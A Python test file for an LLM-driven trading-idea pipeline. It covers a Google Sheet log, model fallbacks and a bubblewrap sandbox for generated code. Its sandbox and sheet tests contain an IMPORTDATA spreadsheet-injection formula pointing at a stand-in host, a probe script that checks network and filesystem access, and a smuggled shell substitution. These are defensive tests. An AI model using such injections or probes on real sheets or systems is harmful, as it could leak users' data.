"""Steps 1 to 6 with scripted models, an in-memory sheet and a pretend funnel."""

import http.client
import json
import re
import subprocess
from dataclasses import replace
from datetime import date
from pathlib import Path

import pytest
from typer.testing import CliRunner

from algua.cli import funnel_cmd
from algua.cli.main import app
from algua.funnel import ask, drive, facts, jail, panel, sheet, steps, themes, work
from algua.funnel.google import DriveError
from algua.funnel.ledger import Refused
from algua.funnel.score import Scorer
from algua.markets.specs import TRADED
from algua.primitives.flock import file_lock
from tests.test_drive_client import FakeTransport, _client
from tests.test_drive_client_writes import SheetSim

CARD = {"name": "gold_gap", "markets": ["GC"], "who_pays": "hedgers", "signal": "a gap",
        "entry": "08:00, against it", "exit": "stop, target, close", "stop_pct": 20,
        "target_pct": 40, "expected_gain_pct": 5.0, "days_per_year": 60, "regime": None,
        "why_it_lasts": "they must", "what_would_prove_it_wrong": "no reversal"}
FACTS = {m: {"cost": 1.0} for m in TRADED}


class Book:
    """The sheet as the Drive client offers it, in memory."""

    def __init__(self):
        self.rows, self.files = [], []

    def ensure_header(self, name, tab, header, required=()):
        self.header = header

    def read_tab(self, name, tab, required):
        return [{**dict.fromkeys(self.header, ""), **r, "_row": str(i)}
                for i, r in enumerate(self.rows, 2)]

    def append_rows(self, name, tab, rows):
        self.rows += [dict(r) for r in rows]

    def update_cells(self, name, tab, row, values):
        self.rows[row - 2] |= values

    def add_file(self, name, text):
        self.files.append((name, text))
        return f"link-{len(self.files)}"


STARTS = {"Pitch 20": "pitch", "Another model": "pick", "Make the": "card", "Try to": "attack",
          "Write this": "code", "Does this": "faithful", "This trading": "fix",
          "Write the one": "lesson"}


class Model:
    """Answers by what the question is about; ``say`` overrides one kind for one test."""

    def __init__(self, **say):
        self.say, self.asked, self.cards = say, [], 0

    def __call__(self, question):
        kind = next(k for start, k in STARTS.items() if question.startswith(start))
        self.asked.append((kind, question))
        if kind in self.say:
            got = self.say[kind]
            got = got.pop(0) if isinstance(got, list) else got
            if isinstance(got, Exception):
                raise got
            return got if isinstance(got, str) else json.dumps(got)
        if kind == "card":
            self.cards += 1
            return json.dumps(CARD | {"name": f"gold_gap_{self.cards}"})
        return {"pitch": json.dumps([{"pitch": f"idea {n}", "who_pays": "x"} for n in range(20)]),
                "pick": "[2, 5, 9]", "attack": '{"defect": null, "proof": ""}',
                "code": "```python\nPARAMS = {}\n```", "lesson": "Gaps  in gold\nkeep going.",
                "faithful": '{"faithful": true, "difference": ""}',
                "fix": '{"fix": null, "reason": ""}'}[kind]


class Pretend:
    """The funnel's commands, with the answers a test wants."""

    def __init__(self, **say):
        self.say, self.calls = say, []

    def __getattr__(self, name):
        def call(*args):
            self.calls.append((name, *args))
            if name in self.say:
                got = self.say[name]
                return got.pop(0) if isinstance(got, list) else got
            return {"check": {"ok": True, "markets": ["GC"]},
                    "test": {"passed": True, "gross_t": 1.5, "net_t": 0.9, "trades": 300},
                    "losses": {"kept": [], "tries_left": 3, "menu": ["only_wild"], "trades": {}},
                    "fix": {"kept": True, "early_t": 1.2, "helps_late": True},
                    "screen": {"passed": False, "checks": {"t_at_bar": False}}}[name]
        return call


@pytest.fixture
def desk(tmp_path):
    def make(model=None, funnel=None, book=None, tried=(), themes=None):
        model, book = model or Model(), book or Book()
        return work.Work(tmp_path, model, model, funnel or Pretend(), sheet.Sheet(book), FACTS,
                         tried, themes), model, book
    return make


def _one(desk, **kwargs):
    """One owner idea all the way."""
    book = kwargs.setdefault("book", Book())
    book.rows.append({"pitch": "buy gold at eight"})
    w, model, book = desk(**kwargs)
    w.run(0)
    return w.ideas()[0], model, book


def test_a_batch_runs_to_the_number_of_cards_and_fills_the_sheet(desk, tmp_path):
    w, model, book = desk()
    got = w.run(4)
    assert got == {"ideas": 4, "cards": 4, "ended_at": {"screen": 4}, "to_review": []}
    assert [r["pitch"] for r in book.rows] == ["idea 1", "idea 4", "idea 8", "idea 1"]
    row = book.rows[0]
    assert row["id"] == "f0001" and row["step"] == "finished" and row["markets"] == "GC"
    assert row["result"].startswith("screen: failed t at bar [2010-2018: t 1.5 before costs, 0.9")
    assert row["lesson"] == "Gaps in gold keep going." and row["frozen copy"] == "link-1"
    assert "Signal: a gap" in book.files[0][1] and "PARAMS = {}" in book.files[0][1]
    second = [q for k, q in model.asked if k == "pitch"][1]
    assert "Gaps in gold keep going." in second and "- idea 4" in second
    assert themes.THEMES["failures"][:20] in second
    assert w.run(4)["ideas"] == 4  # nothing left to do


def test_themes_take_turns_and_links_are_used_once(desk):
    texts = iter(["A paper", None, None])
    mine = themes.Themes(["link A", "link B", "link C"], lambda: next(texts))
    pitches = [{"pitch": f"idea {n}", "who_pays": "x", "link": n % 3 + 1} for n in range(20)]
    funnel = Pretend()
    w, model, _ = desk(model=Model(pitch=json.dumps(pitches), pick="[2, 3, 4]"), funnel=funnel,
                       themes=mine)
    w.run(7)
    assert [i["from"] for i in w.ideas()] == ["links"] * 3 + ["reading"] * 3 + ["forced"]
    assert w.ideas()[0]["pitch"] == "idea 1 [From this link: link B]"
    assert [c[2] for c in funnel.calls if c[0] == "test"] == [True] * 3 + [False] * 4
    asked = [q for k, q in model.asked if k == "pitch"]
    assert "2. link B" in asked[0] and "A paper" in asked[1]
    used = [{"pitch": f"x [From this link: {x}]", "from": "forced"} for x in mine.links]
    assert mine.next(used)[0] == "failures"  # every link used, nothing to read


def test_three_picks_need_three_links(desk):
    pitches = [{"pitch": f"idea {n}", "who_pays": "x", "link": n % 3 + 1} for n in range(20)]
    model = Model(pitch=json.dumps(pitches), pick=["[1, 4, 2]", '[1, "1", 2]', "[1, 2, 3]"])
    w, model, _ = desk(model=model, themes=themes.Themes(["link A", "link B", "link C"]))
    w.run(3)
    assert [i["pitch"][-7:] for i in w.ideas()] == ["link A]", "link B]", "link C]"]


def test_an_owner_row_enters_at_the_case_and_is_taken_once(desk):
    idea, _, book = _one(desk)
    assert idea["from"] == "owner" and idea["id"] == "f0001" and len(book.rows) == 1
    assert book.rows[0]["card"].startswith("gold_gap_1")


def test_a_row_claimed_just_before_a_crash_is_not_lost(desk):
    idea, _, _ = _one(desk, book=_book_with({"id": "f0007", "pitch": "an old claim"}))
    assert idea["id"] == "f0007" and idea["step"] == "done"


def _book_with(row):
    book = Book()
    book.rows.append(row)
    return book


@pytest.mark.parametrize("change, why", [
    ({"expected_gain_pct": 2.9}, "3 times the cost in GC"), ({"days_per_year": 12}, "under 20")])
def test_a_case_that_fails_arithmetic_is_never_coded(desk, change, why):
    idea, model, _ = _one(desk, model=Model(card=CARD | change))
    assert why in idea["stopped"] and idea["step"] == "done"
    assert "code" not in {k for k, _ in model.asked}


def test_ideas_stopped_by_their_guess_are_tested_once_reopened(desk, tmp_path, monkeypatch):
    small = [json.dumps(CARD | {"name": f"small_{n}"} | change) for n, change in enumerate(
        ({"expected_gain_pct": 2}, {"days_per_year": 9}, {}))]
    book, funnel = Book(), Pretend()
    book.rows += [{"pitch": f"idea {n}"} for n in range(3)]
    w, model, _ = desk(model=Model(card=small), funnel=funnel, book=book)
    w.run(0)
    stops = [i["stopped"] for i in w.ideas()]
    assert [s[:9] for s in stops] == ["the case:"] * 2 + ["screen: f"]
    monkeypatch.setenv("ALGUA_FUNNEL_WORK", str(tmp_path))
    got = CliRunner().invoke(app, ["funnel", "reopen"])
    assert json.loads(got.stdout)["ideas"] == ["f0001", "f0002"]
    assert book.rows[0]["step"] == "finished"
    model.asked.clear()
    assert w.run(3) == {"ideas": 3, "cards": 3, "ended_at": {"screen": 3}, "to_review": []}
    attacks = [q for k, q in model.asked if k == "attack"]
    assert "small_1" not in attacks[0] and "small_2" in attacks[0]  # it waits for its own attack
    assert "small_0" in attacks[1] and not {"pitch", "card"} & {k for k, _ in model.asked}
    assert [Path(c[1]).stem for c in funnel.calls if c[0] == "test"] == [
        "small_2", "small_0", "small_1"]
    assert [i.get("guess", {}).get("stopped") for i in w.ideas()] == [*stops[:2], None]
    assert json.loads(CliRunner().invoke(app, ["funnel", "reopen"]).stdout)["reopened"] == 0


def test_a_card_without_its_numbers_is_sent_back(desk):
    cards = [json.dumps(CARD | {"expected_gain_pct": x}) for x in (None, float("nan"), 5.0)]
    idea, model, _ = _one(desk, model=Model(card=cards))
    assert idea["card"]["expected_gain_pct"] == 5.0
    assert "if the cause is right" in [q for k, q in model.asked if k == "card"][1]


def test_only_a_proven_defect_stops_an_idea(desk):
    unlikely = {"defect": "unlikely", "proof": "I doubt it"}
    idea, model, _ = _one(desk, model=Model(attack=[unlikely, {"defect": None, "proof": ""}]))
    assert idea["stopped"].startswith("screen")  # sent back once, then accepted
    assert "was refused" in [q for k, q in model.asked if k == "attack"][1]


def test_a_repeat_must_name_a_real_idea(desk):
    claim = {"defect": "repeat", "repeats": "made_up", "proof": "same"}
    idea, _, _ = _one(desk, tried=["orb"], model=Model(attack=[claim, claim | {"repeats": "orb"}]))
    assert idea["stopped"] == "attack: repeat. same"


def test_code_is_repaired_with_the_reason_then_given_up(desk):
    bad = {"ok": False, "error": "LookAhead: peeks"}
    good = {"ok": True, "markets": ["GC"]}
    idea, model, _ = _one(desk, funnel=Pretend(check=[bad, good]))
    assert idea["stopped"].startswith("screen")
    assert "LookAhead: peeks" in [q for k, q in model.asked if k == "code"][1]


def test_code_that_never_works_stops_before_any_test(desk):
    funnel = Pretend(check={"ok": True, "markets": ["CL"]})
    idea, _, book = _one(desk, funnel=funnel)
    assert idea["stopped"] == "code: MARKETS differ from the card's"
    assert "test" not in {c[0] for c in funnel.calls} and not book.files


def test_fixes_go_on_until_none_is_chosen(desk):
    pick = {"fix": "only_wild", "reason": "forced sellers appear in wild markets"}
    idea, model, book = _one(desk, model=Model(fix=[pick, {"fix": None, "reason": ""}]))
    assert [f["fix"] for f in idea["fixes"]] == ["only_wild"]
    assert "[fixes kept: only_wild]" in book.rows[0]["result"]
    lesson = [q for k, q in model.asked if k == "lesson"][0]
    assert "early_t" in lesson and "helps_late" not in lesson  # nothing of the late years


def test_a_pass_waits_for_review(desk):
    idea, _, book = _one(desk, funnel=Pretend(screen={"passed": True, "checks": {}}))
    assert idea["step"] == "review" and "waiting for review" in book.rows[0]["result"]


@pytest.mark.parametrize("kind, answer, at", [
    ("attack", "no json", "attack"), ("attack", {"defect": "peeks", "proof": 5}, "attack"),
    ("faithful", {"faithful": False, "difference": ""}, "code"),
    ("faithful", {"faithful": 1}, "code"), ("card", [1], "case")])
def test_a_useless_answer_ends_the_idea(desk, kind, answer, at):
    idea, _, _ = _one(desk, model=Model(**{kind: json.dumps(answer)}))
    assert idea["stopped"] == f"{at}: the model gave no usable answer"


def test_a_theme_without_usable_pitches_is_left_for_this_run(desk):
    good = json.dumps([{"pitch": f"idea {n}", "who_pays": "x"} for n in range(20)])
    w, _, _ = desk(model=Model(pitch=["no", "no", "no", good]))
    w.run(3)
    assert {i["from"] for i in w.ideas()} == {"failures"} and w.useless == {"forced"}
    w, _, _ = desk(model=Model(pitch="no"))
    with pytest.raises(ask.BadAnswer, match="no theme"):
        w.run(6)


def test_pitches_that_are_never_usable_stop_the_batch_across_runs(desk):
    good = [{"pitch": f"idea {n}", "who_pays": "x"} for n in range(20)]
    with pytest.raises(ask.BadAnswer, match="no theme"):
        desk(model=Model(pitch="no"))[0].run(3)  # three themes
    desk(model=Model(pitch=["no", "no", "no", good]))[0].run(3)  # a usable batch starts again
    for why in ("no theme", "pitches in a row"):  # three themes, then the last three
        with pytest.raises((ask.BadAnswer, RuntimeError), match=why):
            desk(model=Model(pitch="no"))[0].run(6)
    w, model, _ = desk(model=Model(pitch="no"))
    with pytest.raises(RuntimeError, match="pitches in a row"):
        w.run(6)
    assert not model.asked


def test_an_idea_that_crashes_the_machine_is_put_aside(desk):
    class Broken(Pretend):
        def test(self, file, link, theme):
            raise RuntimeError("funnel test: exit 137")

    book = Book()
    book.rows += [{"pitch": "too big"}]
    w, _, _ = desk(funnel=Broken(), book=book)
    for _ in range(work.FAULTS - 1):
        with pytest.raises(RuntimeError, match="137"):
            w.run(0)
        assert w.ideas()[0]["step"] == "test"
    assert w.run(0)["cards"] == 0  # it does not use up a card
    idea = w.ideas()[0]
    assert idea["step"] == "done" and idea["stopped"] == "machine: crashed 3 times at test"
    assert not idea["lesson"] and book.rows[0]["result"] == idea["stopped"]
    for n in range(2):  # three such ideas: not bad luck any more
        w.save(idea | {"id": f"f000{n + 2}"})
    assert w.run(0)["cards"] == 0  # a full batch has nothing to refuse
    with pytest.raises(RuntimeError, match="find out why"):
        w.run(1)


def test_a_step_that_kills_the_whole_run_counts_too(desk):
    class Killed(BaseException):
        """As when the kernel or systemd ends the process: no handler of ours runs."""

    class Huge(Pretend):
        def test(self, file, link, theme):
            raise Killed

    book = _book_with({"pitch": "too big"})
    for n in range(work.FAULTS):
        with pytest.raises(Killed):
            desk(funnel=Huge(), book=book)[0].run(0)
        assert desk(book=book)[0].ideas()[0]["faults"] == n + 1
    w, _, _ = desk(funnel=Huge(), book=book)
    w.run(0)  # not tried a fourth time
    assert w.ideas()[0]["stopped"] == "machine: crashed 3 times at test"
    assert book.rows[0]["step"] == "finished"


def test_a_refusal_ends_the_idea_at_once_and_is_no_crash(desk):
    class Strict(Pretend):
        def test(self, file, link, theme):
            raise Refused("PARAMS must be 4411.25")

    idea, model, _ = _one(desk, funnel=Strict())
    assert idea["stopped"] == "test: the funnel refused it" and "faults" not in idea
    assert "4411.25" not in str(model.asked)  # nothing the idea said on real prices


def test_google_refusing_one_idea_counts_and_google_away_does_not(desk):
    class Away(Book):
        code = "drive_unavailable"

        def add_file(self, name, text):
            raise DriveError(self.code)

    book = Away()
    book.rows.append({"pitch": "buy gold at eight"})
    w, _, _ = desk(book=book)
    for _ in range(4):
        with pytest.raises(DriveError):
            w.run(0)
    assert "faults" not in w.ideas()[0]
    book.code = "drive_http"
    for _ in range(work.FAULTS - 1):
        with pytest.raises(DriveError):
            w.run(0)
    w.run(0)
    assert w.ideas()[0]["stopped"] == "machine: crashed 3 times at test"


def test_no_text_of_a_model_becomes_a_formula(desk, tmp_path):
    """With the real Drive client; its pretend server refuses any write that is not RAW."""
    server = SheetSim([])
    client = _client(tmp_path, FakeTransport(server))
    view = sheet.Sheet(client)
    idea = {"id": "f0001", "pitch": '=IMPORTDATA("https://x.example/"&A2)', "who_pays": "@x",
            "from": "reading", "step": "done", "stopped": "+1", "lesson": "-1", "updated": "2026"}
    assert view.write([sheet.sheet_row(idea)]) == []
    assert server.values[1][1:3] == [idea["pitch"], "@x"]
    view.write([sheet.sheet_row(idea)])  # it reads back as it was written: nothing to send
    assert server.ops.count("append") == 1 and "update" not in server.ops
    view.write([sheet.sheet_row(idea | {"lesson": "=1+1"})])
    assert "=1+1" in server.values[1] and server.ops.count("update") == 1


def test_a_row_google_refuses_stops_nothing(desk):
    class Strict(Book):
        def update_cells(self, name, tab, row, values):
            if row == 2 and "step" in values:
                raise DriveError("drive_http")
            super().update_cells(name, tab, row, values)

    book = Strict()
    book.rows += [{"pitch": "buy gold at eight"}, {"pitch": "sell gold at nine"}]
    w, _, _ = desk(book=book)
    w.run(0)
    assert {i["step"] for i in w.ideas()} == {"done"}
    assert "step" not in book.rows[0] and book.rows[1]["step"] == "finished"


def test_a_link_idea_brought_back_from_the_sheet_is_still_one(desk, tmp_path):
    pitches = [{"pitch": f"idea {n}", "who_pays": "x", "link": n % 3 + 1} for n in range(20)]
    mine, funnel = themes.Themes(["link A", "link B", "link C"]), Pretend()
    w, _, book = desk(model=Model(pitch=json.dumps(pitches), pick="[1, 2, 3]"), themes=mine,
                      funnel=funnel)
    w.run(3)
    for p in (tmp_path / "ideas").glob("*.json"):
        p.unlink()
    book.rows[0]["from"] = ""  # the owner may edit the sheet
    book.rows += [{"pitch": "mine"}, {"id": "f0009", "pitch": "a paper's", "from": "reading"}]
    funnel.calls.clear()
    w.run(0)
    assert [i["from"] for i in w.ideas()] == ["links"] * 3 + ["owner", "reading"]
    assert [c[2] for c in funnel.calls if c[0] == "test"] == [True] * 3 + [False] * 2
    assert [c[3] for c in funnel.calls if c[0] == "test"] == ["links"] * 3 + ["owner", "reading"]


def test_an_owner_row_marked_blind_goes_to_the_test_as_blind(desk):
    funnel = Pretend()
    book = _book_with({"pitch": "buy gold at eight", "from": "blind"})
    w, _, _ = desk(funnel=funnel, book=book)
    w.run(0)
    assert w.ideas()[0]["from"] == "blind"
    assert [c[2:] for c in funnel.calls if c[0] == "test"] == [(False, "blind")]


def test_the_jail_passes_the_theme_to_the_test(tmp_path, monkeypatch):
    box = jail.JailedFunnel(tmp_path / "panel", tmp_path / "ledger" / "ledger.db")
    seen = []
    monkeypatch.setattr(jail.JailedFunnel, "_run", lambda self, *args: seen.append(args) or {})
    box.test(tmp_path / "x.py", False, "reading")
    box.test(tmp_path / "x.py", True, "links")
    assert seen == [("test", str(tmp_path / "x.py"), "--from", "reading"),
                    ("test", str(tmp_path / "x.py"), "--link", "--from", "links")]


def test_two_rows_with_one_id_are_two_ideas(desk):
    book = Book()
    book.rows += [{"id": "f0007", "pitch": "one"}, {"id": "f0007", "pitch": "two"}]
    w, _, _ = desk(book=book)
    w.take_in()
    assert [(i["id"], i["pitch"]) for i in w.ideas()] == [("f0007", "one"), ("f0008", "two")]


def test_a_long_text_fits_its_cell(desk):
    idea, _, book = _one(desk, model=Model(card=CARD | {"signal": "x" * 60_000}))
    assert len(book.rows[0]["card"]) == sheet.CELL and len(idea["card"]["signal"]) == 60_000


def test_models_that_never_make_a_card_stop_the_batch(desk):
    w, model, _ = desk(model=Model(card="no json"))
    with pytest.raises(RuntimeError, match="no card"):
        w.run(50)
    assert len(w.ideas()) == 6
    asked = len(model.asked)
    with pytest.raises(RuntimeError, match="no card"):
        w.run(50)  # the timer's next try asks nothing
    assert len(model.asked) == asked


def test_writers_do_not_learn_that_only_the_late_years_failed(desk):
    late = {"passed": False, "checks": {"t_at_bar": True, "link_holds_later": False}}
    both = {"passed": False, "checks": {"t_at_bar": False, "link_holds_later": False}}
    for n, got in enumerate((late, both), 1):  # the two look the same to writers
        w, model, book = desk(funnel=Pretend(screen=got), book=_book_with(
            {"id": f"f000{n}", "pitch": "gold [From this link: gold then copper]"}))
        w.run(0)
        idea = w.ideas()[n - 1]
        assert idea["from"] == "links" and idea["stopped"] == "screen: failed"
        assert idea["screen"]["failed"][-1] == "link_holds_later"  # the record keeps it
        assert "holds later" not in book.rows[0]["result"] + str([q for _, q in model.asked])


def test_an_idea_without_a_t_still_has_its_row_and_lesson(desk):
    test = {"passed": False, "gross_t": None, "net_t": None, "trades": 0, "checks": {"x": False}}
    _, model, book = _one(desk, funnel=Pretend(test=test))
    assert "t none before costs, none after, 0 trades" in book.rows[0]["result"]
    assert "helps_late" not in [q for k, q in model.asked if k == "lesson"][0]


def test_a_run_goes_on_where_it_stopped(desk, tmp_path):
    book = Book()
    book.rows.append({"pitch": "buy gold at eight"})
    w, _, _ = desk(model=Model(attack=ask.NoModel("down")), book=book)
    with pytest.raises(ask.NoModel):
        w.run(0)
    assert w.ideas()[0]["step"] == "attack"
    again, model, _ = desk(book=book)
    again.run(0)
    assert again.ideas()[0]["step"] == "done" and "card" not in {k for k, _ in model.asked}


# --- one question -------------------------------------------------------------------------------
def _seam(tmp_path, body):
    path = tmp_path / "seam.sh"
    path.write_text("#!/usr/bin/env bash\n" + body)
    path.chmod(0o755)
    return path


def test_the_next_model_answers_when_one_is_down(tmp_path):
    seam = _seam(tmp_path, '[[ "$*" == *first* ]] && exit 3\n'
                 'printf "<<<ANSWER\\nyour answer\\nANSWER>>>\\n<<<ANSWER\\nyes\\nANSWER>>>\\n"')
    assert ask.asker(["x/first", "x/second"], tmp_path / "logs", seam)("?") == "yes"
    with pytest.raises(ask.NoModel):
        ask.asker(["x/first"], tmp_path / "logs", seam)("?")


def test_a_timeout_or_a_crash_of_the_model_is_not_an_answer(tmp_path):
    for code, kind in ((124, ask.NoModel), (3, ask.NoModel), (2, ask.NoAgent), (1, ask.NoAgent)):
        with pytest.raises(kind, match=f"exit {code}"):
            ask.asker(["x/m"], tmp_path / "logs", _seam(tmp_path, f"exit {code}"))("?")


def test_a_broken_script_is_not_hidden_by_a_model_at_its_limit(tmp_path, monkeypatch):
    seam = _seam(tmp_path, '[[ "$*" == *first* ]] && exit 3\nexit 2')
    with pytest.raises(ask.NoAgent, match="exit 3.*exit 2"):
        ask.asker(["x/first", "x/second"], tmp_path / "logs", seam)("?")
    monkeypatch.setattr(ask, "KILL", 0.2)
    with pytest.raises(ask.NoModel, match="exit 124"):
        ask.asker(["x/m"], tmp_path / "logs", _seam(tmp_path, "exec sleep 5"))("?")


def test_a_broken_agent_script_fails_the_run_and_spares_the_idea(desk):
    book = Book()
    book.rows.append({"pitch": "buy gold at eight"})
    w, _, _ = desk(model=Model(attack=ask.NoAgent("exit 2")), book=book)
    for _ in range(4):
        with pytest.raises(ask.NoAgent):
            w.run(0)
    assert w.ideas()[0]["step"] == "attack" and "faults" not in w.ideas()[0]


def test_an_answer_without_marks_is_refused(tmp_path):
    with pytest.raises(ask.BadAnswer):
        ask.asker(["x/m"], tmp_path / "logs", _seam(tmp_path, "echo yes"))("?")
    with pytest.raises(ask.BadAnswer):  # our own example, sent back
        ask.asker(["x/m"], tmp_path / "logs", _seam(tmp_path, 'cat "$6"'))("?")


def test_every_prompt_takes_its_values():
    for path in themes.PROMPTS.glob("*.md"):
        names = set(re.findall(r"\$(\w+)", path.read_text()))
        assert "$" not in themes.prompt(path.stem, **dict.fromkeys(names, "x"))


# --- the jail -----------------------------------------------------------------------------------
def test_the_jail_shows_only_what_a_command_needs(tmp_path, monkeypatch):
    monkeypatch.setenv("ALGUA_DRIVE_CREDENTIALS", "secret-path")
    monkeypatch.setattr(jail.shutil, "which", lambda name: "/usr/bin/bwrap")
    data = tmp_path / "algua-data" / "funnel"
    box = jail.JailedFunnel(data / "panel", data / "ledger" / "ledger.db")
    for args in (("check", "x.py"), ("test", "x.py", "--link"), ("screen", "gold_gap")):
        got = box.command(*args)
        shown = {got[i + 1] for i, x in enumerate(got) if x in ("--ro-bind", "--bind")}
        wanted = {*jail.SYSTEM, str(jail.ROOT / "algua"), str(box.algua.parents[1])}
        wanted |= {args[1]} if args[0] != "screen" else set()
        wanted |= {str(data / "panel"), str(data / "ledger")} if args[0] != "check" else set()
        assert wanted <= shown
        for extra in shown - wanted:  # uv's own python, under its short name and its real one
            assert (Path(extra) / "bin" / "python3").exists() and "cpython-3" in Path(extra).name
        assert "--unshare-net" in got and "--clearenv" in got and "secret-path" not in got
        assert got.count("--bind") == (args[0] != "check")  # only the ledger is writable


PROBE = """
import os, socket
try:
    socket.create_connection(("1.1.1.1", 53), 2)
    net = "open"
except OSError:
    net = "cut"
raise ValueError(f"net {net}, env {sorted(os.environ)}, root {sorted(os.listdir('/'))}, "
                 f"home {os.path.exists(HOME)}, package {os.access(PACKAGE, os.W_OK)}")
"""


def test_the_jail_finds_a_python_behind_uvs_short_name(tmp_path):
    real = tmp_path / "cpython-3.12.16" / "bin"
    real.mkdir(parents=True)
    (real / "python3.12").write_text("")
    (tmp_path / "cpython-3.12").symlink_to(real.parent)
    env = tmp_path / ".venv" / "bin"
    env.mkdir(parents=True)
    (env / "python").symlink_to(tmp_path / "cpython-3.12" / "bin" / "python3.12")
    found = jail._pythons(env / "python")
    assert {str(tmp_path / "cpython-3.12"), str(real.parent.resolve())} <= set(found)


def _bwrap_works():
    """Some hosts have a bwrap that their security settings do not let run."""
    return bool(jail.shutil.which("bwrap")) and not subprocess.run(
        ["bwrap", "--ro-bind", "/", "/", "--unshare-net", "true"], capture_output=True).returncode


@pytest.mark.skipif(not _bwrap_works(), reason="needs a working bwrap (the server has one)")
def test_code_in_the_real_jail_sees_nothing_of_the_host(tmp_path):
    (tmp_path / "secret").write_text("x")
    idea = tmp_path / "probe.py"
    idea.write_text(f"HOME = {str(tmp_path / 'secret')!r}\nPACKAGE = {str(jail.ROOT / 'algua')!r}\n"
                    + PROBE)
    got = jail.JailedFunnel(tmp_path / "panel", tmp_path / "l" / "ledger.db").check(idea)["error"]
    assert "net cut" in got and "home False" in got and "package False" in got
    assert "DRIVE" not in got and "'var'" not in got and "'root'" not in got


def test_the_jail_reads_the_commands_own_answer(tmp_path, monkeypatch):
    def say(text, code=0):
        monkeypatch.setattr(jail.JailedFunnel, "command", lambda self, *a: [
            "/bin/sh", "-c", f"printf '%s' '{text}'; exit {code}"])
        return jail.JailedFunnel(tmp_path, tmp_path / "l")

    plain = (tmp_path, False, "owner")
    assert say('noise {"a": 1}\n{"ok": true, "passed": true}').test(*plain)["passed"]
    assert say('{"ok": false, "error": "x"}', 1).check(tmp_path)["error"] == "x"
    glued = "noise" + json.dumps({"ok": True, "checks": {"runs": False}}, indent=2)
    assert say(glued).screen("x")["checks"] == {"runs": False}
    with pytest.raises(RuntimeError, match="no panel"):
        say('{"ok": false, "error": "no panel"}', 1).screen("x")
    for odd in ([{}], [[1], None, "trades"], {"trades": [{"trades": {}}]}, "x", 1e999, None):
        got = say(json.dumps({"passed": False, "checks": odd, "link": odd})).test(*plain)
        assert got["passed"] is False  # no forged form is a crash of the machine
    with pytest.raises(Refused, match="new name"):
        say('{"ok": false, "error": "a new name", "code": "idea_refused"}', 1).test(*plain)
    with pytest.raises(RuntimeError, match="exit 137"):
        say("", 137).losses("x")
    assert "exit 137" in say("", 137).check(tmp_path)["error"]  # the writer can repair it
    with pytest.raises(RuntimeError, match="exit 1"):  # the jail itself is broken
        say("", "$(echo bwrap: no >&2; echo 1)").check(tmp_path)
    forged = {"passed": False, "checks": {"rose in March 2021": False, "trades_enough": False},
              "error": "gold fell in 2022", "gross_t": "4411.25", "trades": 7, "hint": 2021}
    assert say(json.dumps(forged)).test(*plain) == {
        "passed": False, "checks": {"trades_enough": False}, "gross_t": None, "trades": 7,
        "error": "its rule breaks"}  # nothing the idea's code says reaches writers or the sheet
    monkeypatch.setattr(jail, "SECONDS", 0.1)
    monkeypatch.setattr(jail.JailedFunnel, "command", lambda self, *a: ["/bin/sleep", "5"])
    box = jail.JailedFunnel(tmp_path, tmp_path / "l")
    assert "ran longer" in box.check(tmp_path)["error"]  # the writer can make it faster
    with pytest.raises(RuntimeError, match="ran longer"):  # a slow server is not the idea's fault
        box.test(*plain)


# --- what writers see, and the command ------------------------------------------------------------
def test_writers_facts_stop_before_2019():
    whole = panel.synthetic(160, date(2018, 9, 3))
    early = sum(d < steps.EARLY[1] for d in whole.days)
    assert 60 < early < 100  # the panel goes on into 2019
    cut = replace(whole, days=whole.days[:early],
                  bars={k: v[:early] for k, v in whole.bars.items()},
                  contract={k: v[:early] for k, v in whole.contract.items()})
    got = facts.facts(Scorer(whole))
    assert got == facts.facts(Scorer(cut)) and set(got) == set(TRADED)
    gold = got["GC"]
    assert gold["cost"] > 0 and set(gold["range"]) == {"night", "open", "midday", "afternoon"}


def test_the_work_command_puts_the_parts_together(tmp_path, monkeypatch):
    home, book, made = tmp_path / "work", Book(), []
    home.mkdir()
    (home / "tried.txt").write_text("old_one\n")
    (home / "links.json").write_text(json.dumps({"links": [{"text": f"link {x}"} for x in "ABC"]}))
    pitches = [{"pitch": f"idea {n}", "who_pays": "x", "link": n % 3 + 1} for n in range(20)]
    model = Model(pitch=json.dumps(pitches), pick="[1, 2, 3]")
    for name, value in (("WORK", home), ("LEDGER", tmp_path / "ledger" / "ledger.db"),
                        ("WRITER", "x/one"), ("CRITIC", "x/two")):
        monkeypatch.setenv(f"ALGUA_FUNNEL_{name}", str(value))
    monkeypatch.setattr(panel.Panel, "load",
                        classmethod(lambda cls, path: panel.synthetic(60, date(2018, 6, 1))))
    monkeypatch.setattr(ask, "asker", lambda models, logs: made.append(list(models)) or model)
    monkeypatch.setattr(drive.DriveClient, "from_env", classmethod(lambda cls: book))
    monkeypatch.setattr(jail, "JailedFunnel", lambda panel, ledger: Pretend())
    got = CliRunner().invoke(app, ["funnel", "work", "--cards", "2"])
    assert got.exit_code == 0 and json.loads(got.stdout)["cards"] == 2
    assert made == [["x/one"], ["x/two"]] and (tmp_path / "ledger").is_dir()
    assert book.rows[0]["pitch"] == "idea 0 [From this link: link A]"
    assert "old_one" in [q for k, q in model.asked if k == "pick"][0]

    book.rows.append({"pitch": "one more"})
    model.say["card"] = ask.NoModel("x/one: exit 3")  # the next run goes on from here
    got = CliRunner().invoke(app, ["funnel", "work", "--cards", "2"])
    assert got.exit_code == 0 and "exit 3" in json.loads(got.stdout)["waiting"]
    with file_lock(home / "lock"):
        before = len(made)
        got = CliRunner().invoke(app, ["funnel", "work", "--cards", "2"])
        assert len(made) == before  # refused before it set anything up
    assert got.exit_code == 1 and "another process" in json.loads(got.stdout)["error"]
    with monkeypatch.context() as fresh:  # a new host has no work folder yet
        fresh.setenv("ALGUA_FUNNEL_WORK", str(tmp_path / "new" / "work"))
        assert CliRunner().invoke(app, ["funnel", "work", "--cards", "0"]).exit_code == 0
    model.say["card"] = ask.NoAgent("exit 2")  # a person has to look
    assert CliRunner().invoke(app, ["funnel", "work", "--cards", "2"]).exit_code == 1
    monkeypatch.setenv("ALGUA_FUNNEL_CRITIC", "x/one")
    assert CliRunner().invoke(app, ["funnel", "work", "--cards", "2"]).exit_code == 1


def test_reading_is_fetched_when_none_waits_and_may_fail(tmp_path, monkeypatch):
    from algua.futures import idea_sources

    waiting = [None, {"title": "T", "url": "u", "text": "body"}, None, None]
    monkeypatch.setattr(idea_sources, "take", lambda base, who: waiting.pop(0))
    monkeypatch.setattr(idea_sources, "fetch_arxiv", lambda base, sources: None)
    assert funnel_cmd._next_reading(tmp_path) == "T\nu\n\nbody"

    for error in (OSError("no network"), http.client.IncompleteRead(b"")):
        def down(base, sources, error=error):
            raise error

        waiting[:] = [None, None]
